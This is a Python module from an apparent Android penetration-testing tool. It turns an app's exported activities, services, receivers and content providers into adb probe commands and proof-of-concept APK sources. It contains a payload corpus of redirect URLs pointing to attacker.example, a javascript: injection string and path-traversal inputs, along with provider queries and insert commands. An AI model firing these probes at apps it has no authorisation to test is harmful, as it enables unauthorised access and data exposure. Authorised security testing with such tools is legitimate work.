"""IntentFuzzer (plan D1): turn exported components into replayable probes.

Every probe comes in two forms, because they answer different questions:

* **adb commands** — fastest way to prove the boundary is open on a real device.
  ``am start``/``am broadcast``/``content query`` need no installation and the
  result is visible in ``dumpsys``/``logcat`` within a second.
* **a PoC APK source tree** — required when the bug is *"another app can do X"*
  rather than *"the shell can do X"*. A report that shows a third-party app
  performing the action is much harder to dispute than a shell command.

Nothing here executes anything. Generation is pure text so the operator (and the
scope gate) can inspect the exact commands before they touch a device.
"""

from __future__ import annotations

import re
from dataclasses import asdict, dataclass, field
from pathlib import Path
from typing import TYPE_CHECKING, Any

if TYPE_CHECKING:
    from collections.abc import Iterable

    from kestrel.mobile.apk_static import ApkStaticReport, Component


_EXTRA_KEY_CORPUS: tuple[tuple[str, tuple[str, ...]], ...] = (
    ("url", ("https://attacker.example/stryx-probe", "javascript:alert(document.domain)")),
    ("uri", ("https://attacker.example/stryx-probe", "file:///data/local/tmp/stryx-probe")),
    ("link", ("https://attacker.example/stryx-probe",)),
    ("redirect", ("https://attacker.example/stryx-probe",)),
    ("next", ("https://attacker.example/stryx-probe",)),
    ("target", ("https://attacker.example/stryx-probe",)),
    ("file", ("../../../../data/local/tmp/stryx-probe",)),
    ("path", ("../../../../data/local/tmp/stryx-probe",)),
    ("token", ("stryx-probe-token",)),
    ("data", ("stryx-probe",)),
    ("extra", ("stryx-probe",)),
    ("intent", ("stryx-probe",)),
)

_SLUG_RE = re.compile(r"[^a-zA-Z0-9]+")


@dataclass(frozen=True)
class ProbeCase:
    """One generated probe against one component."""

    case_id: str
    package: str
    component: str
    component_kind: str
    action: str | None
    data_uri: str | None
    extras: dict[str, str] = field(default_factory=dict)
    adb_commands: tuple[str, ...] = ()
    expected_signals: tuple[str, ...] = ()
    rationale: str = ""
    requires_reachability: bool = False
    seed_commands: tuple[str, ...] = ()
    """Writes that make an empty provider readable. Only run with writes authorised."""

    def as_dict(self) -> dict[str, Any]:
        return asdict(self)


def _slug(value: str) -> str:
    return _SLUG_RE.sub("_", value).strip("_").lower()


def _component_arg(component: Component, package: str) -> str:
    name = component.name
    if name.startswith("."):
        name = package + name
    elif "." not in name:
        name = f"{package}.{name}"
    return f"{package}/{name}"


def _quote(value: str) -> str:
    return '"' + value.replace('"', '\\"') + '"'


def _activity_cases(package: str, component: Component) -> list[ProbeCase]:
    target = _component_arg(component, package)
    base_id = _slug(component.name)
    cases: list[ProbeCase] = [
        ProbeCase(
            case_id=f"{base_id}__bare",
            package=package,
            component=component.name,
            component_kind=component.kind,
            action=None,
            data_uri=None,
            adb_commands=(f"adb shell am start -W -n {target}",),
            expected_signals=("activity_resumed", "logcat_fatal"),
            rationale=(
                "Launch the exported activity with no extras. If it opens without an in-app "
                "authentication step, the boundary is unauthenticated."
            ),
        )
    ]

    for index, intent_filter in enumerate(component.intent_filters):
        for uri in intent_filter.deeplink_uris:
            cases.append(
                ProbeCase(
                    case_id=f"{base_id}__deeplink_{index}_{len(cases)}",
                    package=package,
                    component=component.name,
                    component_kind=component.kind,
                    action="android.intent.action.VIEW",
                    data_uri=uri,
                    adb_commands=(
                        "adb shell am start -W -a android.intent.action.VIEW "
                        f"-d {_quote(uri)} -n {target}",
                    ),
                    expected_signals=("activity_resumed", "logcat_fatal"),
                    rationale=(
                        "Deliver a browsable deep link straight to the component, bypassing any "
                        "host verification."
                    ),
                )
            )

    for key, values in _EXTRA_KEY_CORPUS:
        for value in values:
            cases.append(
                ProbeCase(
                    case_id=f"{base_id}__extra_{_slug(key)}_{len(cases)}",
                    package=package,
                    component=component.name,
                    component_kind=component.kind,
                    action=None,
                    data_uri=None,
                    extras={key: value},
                    adb_commands=(f"adb shell am start -W -n {target} --es {key} {_quote(value)}",),
                    expected_signals=("activity_resumed", "logcat_fatal", "http_request"),
                    rationale=(
                        f"Inject {key}={value} as an Intent extra. Only meaningful when the "
                        "reachability pass flagged a source-to-sink path for this component."
                    ),
                    requires_reachability=True,
                )
            )
    return cases


def _service_cases(package: str, component: Component) -> list[ProbeCase]:
    target = _component_arg(component, package)
    base_id = _slug(component.name)
    return [
        ProbeCase(
            case_id=f"{base_id}__startservice",
            package=package,
            component=component.name,
            component_kind="service",
            action=None,
            data_uri=None,
            adb_commands=(f"adb shell am startservice -n {target}",),
            expected_signals=("logcat_component_start", "logcat_fatal"),
            rationale="Start the exported service with no caller identity.",
        ),
        ProbeCase(
            case_id=f"{base_id}__foreground_service",
            package=package,
            component=component.name,
            component_kind="service",
            action=None,
            data_uri=None,
            adb_commands=(f"adb shell am start-foreground-service -n {target}",),
            expected_signals=("logcat_component_start", "logcat_fatal"),
            rationale="Some exported services only run through the foreground entry point.",
        ),
    ]


def _receiver_cases(package: str, component: Component) -> list[ProbeCase]:
    target = _component_arg(component, package)
    base_id = _slug(component.name)
    cases = [
        ProbeCase(
            case_id=f"{base_id}__broadcast",
            package=package,
            component=component.name,
            component_kind="receiver",
            action=None,
            data_uri=None,
            adb_commands=(f"adb shell am broadcast -n {target}",),
            expected_signals=("logcat_receiver", "logcat_fatal"),
            rationale="Deliver an explicit broadcast from an unprivileged caller.",
        )
    ]
    cases.extend(
        ProbeCase(
            case_id=f"{base_id}__broadcast_{index}_{_slug(action)[:40]}",
            package=package,
            component=component.name,
            component_kind="receiver",
            action=action,
            data_uri=None,
            adb_commands=(f"adb shell am broadcast -a {action} -n {target} --es stryx_probe 1",),
            expected_signals=("logcat_receiver", "logcat_fatal"),
            rationale=f"Fire the declared action {action} straight at the receiver.",
        )
        for index, intent_filter in enumerate(component.intent_filters)
        for action in intent_filter.actions
    )
    return cases


_ADD_URI_RE = re.compile(r"""addURI\s*\(\s*[^,]+,\s*["']([^"']+)["']""")
_URI_PATH_RE = re.compile(r"""["'](/[A-Za-z0-9_./-]*)["']""")
_PLAIN_PATH_RE = re.compile(r"""^/[A-Za-z0-9_-]+$""")


def provider_paths_from_source(workdir: Path, component: Component) -> tuple[str, ...]:
    """Path segments the provider's own ``UriMatcher`` registers.

    Querying ``/`` is a guess, and on a real provider it returns an
    ``IllegalArgumentException`` we must not mistake for data. The registered paths
    are in the decompiled class, so read them instead of guessing: ``addURI(auth,
    "trackerusers", 1)`` means ``content://<auth>/trackerusers`` is a valid request.
    """
    simple = component.name.rsplit(".", 1)[-1]
    paths: list[str] = []
    for path in workdir.rglob(f"{simple}.java"):
        try:
            text = path.read_text("utf-8", errors="replace")
        except OSError:
            continue
        for match in _ADD_URI_RE.finditer(text):
            candidate = match.group(1).split("/", 1)[0].strip()
            if candidate and candidate != "*" and candidate not in paths:
                paths.append(candidate)
    return tuple(f"/{path}" for path in paths[:4])


_CREATE_TABLE_RE = re.compile(r"CREATE TABLE\s+(\w+)\s*\(([^)]*)\)", re.IGNORECASE)
_AUTO_COLUMN_RE = re.compile(r"^\s*\w+\s+INTEGER\s+PRIMARY\s+KEY", re.IGNORECASE)


def provider_seed_columns(workdir: Path, component: Component) -> tuple[str, ...]:
    """Text columns of the provider's table, from its own ``CREATE TABLE``.

    An empty result from an exported provider proves the read was allowed but says
    nothing about the data. Seeding one row turns that into an observation: either
    the row comes back (data exposure) or the write is refused. The columns have to
    be real, so they are read from the schema instead of guessed — guessing is what
    produced ``Unknown URI`` and a fabricated "rows returned" verdict earlier.
    """
    simple = component.name.rsplit(".", 1)[-1]
    for path in workdir.rglob(f"{simple}.java"):
        try:
            text = path.read_text("utf-8", errors="replace")
        except OSError:
            continue
        for match in _CREATE_TABLE_RE.finditer(text):
            columns: list[str] = []
            for raw in match.group(2).split(","):
                if _AUTO_COLUMN_RE.match(raw):
                    continue
                name = raw.strip().split()[0] if raw.strip() else ""
                if name and name != "id" and name not in columns:
                    columns.append(name)
            if columns:
                return tuple(columns[:3])
    return ()


def seed_commands(uri: str, columns: tuple[str, ...]) -> tuple[str, ...]:
    """``content insert`` commands that create one recognisable row."""
    return tuple(
        f"adb shell content insert --uri {uri} --bind {column}:s:stryx_probe_{column}"
        for column in columns
    )


def _uri_suffix(uri: str) -> str:
    """``_trackerusers`` for a path URI, "" for the bare base authority."""
    if uri.endswith("/"):
        return ""
    return f"_{_slug(uri.rstrip('/').rsplit('/', 1)[-1])}"


def _provider_uris(
    authority: str, component: Component, workdir: Path | None
) -> tuple[tuple[str, str], ...]:
    """``(uri, source)`` pairs to query: registered paths first, then the base."""
    if workdir is not None:
        derived = provider_paths_from_source(workdir, component)
        if derived:
            return tuple(
                (f"content://{authority}{path}", "derived from UriMatcher") for path in derived
            )
    return ((f"content://{authority}/", "guessed base URI"),)


def _provider_cases(
    package: str, component: Component, workdir: Path | None = None
) -> list[ProbeCase]:
    cases: list[ProbeCase] = []
    base_id = _slug(component.name)
    seed_columns = provider_seed_columns(workdir, component) if workdir is not None else ()
    for authority in component.authorities:
        for uri, uri_source in _provider_uris(authority, component, workdir):
            seeds = seed_commands(uri, seed_columns) if seed_columns else ()
            cases.append(
                ProbeCase(
                    case_id=(
                        f"{base_id}__query_{_slug(authority)}"
                        + (
                            f"_{_slug(uri.rstrip('/').rsplit('/', 1)[-1])}"
                            if not uri.endswith("/")
                            else ""
                        )
                    ),
                    package=package,
                    component=component.name,
                    component_kind="provider",
                    action=None,
                    data_uri=uri,
                    adb_commands=(
                        f"adb shell content query --uri {uri}",
                        f"adb shell content query --uri {uri} --projection _id",
                    ),
                    expected_signals=("content_rows", "logcat_fatal"),
                    rationale=(
                        "Query the exported provider as an unrelated app. Rows returned without "
                        f"a permission check is the finding; URI {uri_source}, so a rejection "
                        "means the probe was wrong, not that the provider is safe."
                    ),
                    seed_commands=seeds,
                )
            )
        if component.grant_uri_permissions:
            cases.append(
                ProbeCase(
                    case_id=f"{base_id}__query_traversal_{_slug(authority)}",
                    package=package,
                    component=component.name,
                    component_kind="provider",
                    action=None,
                    data_uri=f"content://{authority}/../../../../data/local/tmp/stryx-probe",
                    adb_commands=(
                        "adb shell content query --uri "
                        f"'content://{authority}/../../../../data/local/tmp/stryx-probe'",
                    ),
                    expected_signals=("content_rows", "logcat_fatal"),
                    rationale=(
                        "Traversal against a provider that grants URI permissions. "
                        "Only report when data outside the provider directory returns."
                    ),
                )
            )
    return cases


def build_probe_cases(
    report: ApkStaticReport,
    *,
    kinds: Iterable[str] = ("activity", "activity-alias", "service", "receiver", "provider"),
    include_reachability_gated: bool = False,
    source_workdir: Path | None = None,
) -> tuple[ProbeCase, ...]:
    """Generate probes for every exported component (and provider authority).

    ``source_workdir`` is a decompiled source tree; when given, provider URIs are
    read from the provider's own ``UriMatcher`` instead of guessed.
    """
    wanted = set(kinds)
    cases: list[ProbeCase] = []
    for component in report.components:
        if not component.exported or component.kind not in wanted:
            continue
        if component.kind in ("activity", "activity-alias"):
            generated = _activity_cases(report.package_name, component)
        elif component.kind == "service":
            generated = _service_cases(report.package_name, component)
        elif component.kind == "receiver":
            generated = _receiver_cases(report.package_name, component)
        elif component.kind == "provider":
            generated = _provider_cases(report.package_name, component, source_workdir)
        else:  # pragma: no cover - kinds is filtered above
            continue
        for case in generated:
            if case.requires_reachability and not include_reachability_gated:
                continue
            cases.append(case)
    return tuple(cases)


def write_probe_script(cases: Iterable[ProbeCase], out_path: str | Path) -> Path:
    """Write a reviewable shell script that runs every case sequentially."""
    path = Path(out_path)
    lines = [
        "#!/usr/bin/env bash",
        "# Generated by kestrel intent-fuzz — review before running.",
        "# Each case is independent; stop at the first confirmed signal.",
        "set -uo pipefail",
        "",
    ]
    for case in cases:
        lines.append(f"# case: {case.case_id} ({case.component_kind} {case.component})")
        if case.rationale:
            lines.append(f"# why: {case.rationale}")
        lines.append(f"# expect: {', '.join(case.expected_signals)}")
        lines.extend(case.adb_commands)
        lines.append("sleep 1")
        lines.append("")
    path.write_text("\n".join(lines), encoding="utf-8")
    path.chmod(0o755)
    return path


_POC_ACTIVITY_TEMPLATE = """package {package};

import android.app.Activity;
import android.content.ComponentName;
import android.content.Intent;
import android.net.Uri;
import android.os.Bundle;

/** Generated PoC: drives one exported component from a separate app identity. */
public class StryxProbeActivity extends Activity {{
    private static final String TARGET_PACKAGE = "{target_package}";
    private static final String TARGET_COMPONENT = "{target_component}";
    private static final String TARGET_KIND = "{kind}";
    private static final String TARGET_ACTION = {action};
    private static final String TARGET_DATA = {data_uri};

    @Override
    protected void onCreate(Bundle savedInstanceState) {{
        super.onCreate(savedInstanceState);
        Intent intent = new Intent();
        intent.setComponent(new ComponentName(TARGET_PACKAGE, TARGET_COMPONENT));
        if (TARGET_ACTION != null) {{
            intent.setAction(TARGET_ACTION);
        }}
        if (TARGET_DATA != null) {{
            intent.setData(Uri.parse(TARGET_DATA));
        }}
        if ("receiver".equals(TARGET_KIND)) {{
            sendBroadcast(intent);
        }} else if ("service".equals(TARGET_KIND)) {{
            startService(intent);
        }} else {{
            startActivity(intent);
        }}
        finish();
    }}
}}
"""

_POC_MANIFEST_TEMPLATE = """<?xml version="1.0" encoding="utf-8"?>
<manifest xmlns:android="http://schemas.android.com/apk/res/android"
    package="{poc_package}">
    <application android:label="stryx-poc">
        <activity android:name=".StryxProbeActivity" android:exported="true">
            <intent-filter>
                <action android:name="android.intent.action.MAIN" />
                <category android:name="android.intent.category.LAUNCHER" />
            </intent-filter>
        </activity>
    </application>
</manifest>
"""

_POC_BUILD_TEMPLATE = """#!/usr/bin/env bash
# Minimal build for the generated PoC app (no gradle required).
# Requires: aapt2, d8 (or dx), apksigner, keytool, and an android.jar.
set -euo pipefail
ANDROID_JAR="${{ANDROID_JAR:-$ANDROID_HOME/platforms/android-34/android.jar}}"
OUT=build
rm -rf "$OUT"; mkdir -p "$OUT/compiled"

aapt2 compile --dir res -o "$OUT/compiled/res.zip" 2>/dev/null || true
aapt2 link -o "$OUT/poc-unsigned.apk" -I "$ANDROID_JAR" \\
  --manifest AndroidManifest.xml -R "$OUT/compiled/res.zip" --auto-add-overlay 2>/dev/null \\
  || aapt2 link -o "$OUT/poc-unsigned.apk" -I "$ANDROID_JAR" --manifest AndroidManifest.xml

javac -source 17 -target 17 -classpath "$ANDROID_JAR" -d "$OUT/classes" \\
  src/{poc_package_path}/StryxProbeActivity.java
d8 --lib "$ANDROID_JAR" --output "$OUT" $(find "$OUT/classes" -name '*.class')

cd "$OUT"
zip -q poc-unsigned.apk classes.dex
keytool -genkeypair -keystore debug.keystore -alias androiddebugkey \\
  -storepass android -keypass android -keyalg RSA -keysize 2048 \\
  -validity 10000 -dname "CN=stryx-poc" 2>/dev/null || true
apksigner sign --ks debug.keystore --ks-pass pass:android --key-pass pass:android \\
  --out poc.apk poc-unsigned.apk
echo "built $(pwd)/poc.apk"
"""


def generate_poc_apk(
    case: ProbeCase,
    out_dir: str | Path,
) -> Path:
    """Write a minimal PoC app source tree for one probe case."""
    root = Path(out_dir) / case.case_id
    source_dir = root / "src"
    poc_package = f"stryx.poc.{_slug(case.case_id)[:32] or 'probe'}"
    package_path = poc_package.replace(".", "/")
    java_dir = source_dir / package_path
    java_dir.mkdir(parents=True, exist_ok=True)
    (root / "res" / "values").mkdir(parents=True, exist_ok=True)
    (root / "res" / "values" / "strings.xml").write_text(
        '<?xml version="1.0" encoding="utf-8"?>\n'
        '<resources><string name="app_name">stryx-poc</string></resources>\n',
        encoding="utf-8",
    )
    (root / "AndroidManifest.xml").write_text(
        _POC_MANIFEST_TEMPLATE.format(poc_package=poc_package), encoding="utf-8"
    )
    action = f'"{case.action}"' if case.action else "null"
    data_uri = f'"{case.data_uri}"' if case.data_uri else "null"
    (java_dir / "StryxProbeActivity.java").write_text(
        _POC_ACTIVITY_TEMPLATE.format(
            package=poc_package,
            target_package=case.package,
            target_component=case.component,
            kind=case.component_kind,
            action=action,
            data_uri=data_uri,
        ),
        encoding="utf-8",
    )
    build = root / "build.sh"
    build.write_text(
        _POC_BUILD_TEMPLATE.format(poc_package=poc_package, poc_package_path=package_path),
        encoding="utf-8",
    )
    build.chmod(0o755)
    (root / "case.json").write_text(_json(case.as_dict()), encoding="utf-8")
    return root


def generate_poc_suite(
    cases: Iterable[ProbeCase],
    out_dir: str | Path,
) -> tuple[Path, ...]:
    """Write one PoC app per case, plus the driver script."""
    cases = tuple(cases)
    root = Path(out_dir)
    root.mkdir(parents=True, exist_ok=True)
    written = tuple(generate_poc_apk(case, root) for case in cases)
    write_probe_script(cases, root / "poc.sh")
    return written


def _json(data: Any) -> str:
    import json  # noqa: PLC0415 - keeps module import light

    return json.dumps(data, indent=2, ensure_ascii=False) + "\n"


def probe_summary(cases: Iterable[ProbeCase]) -> dict[str, Any]:
    """Counts per component kind, for the agent's coverage ledger."""
    counts: dict[str, int] = {}
    by_kind: dict[str, int] = {}
    for case in cases:
        counts[case.component] = counts.get(case.component, 0) + 1
        by_kind[case.component_kind] = by_kind.get(case.component_kind, 0) + 1
    return {"total": sum(counts.values()), "per_component": counts, "per_kind": by_kind}
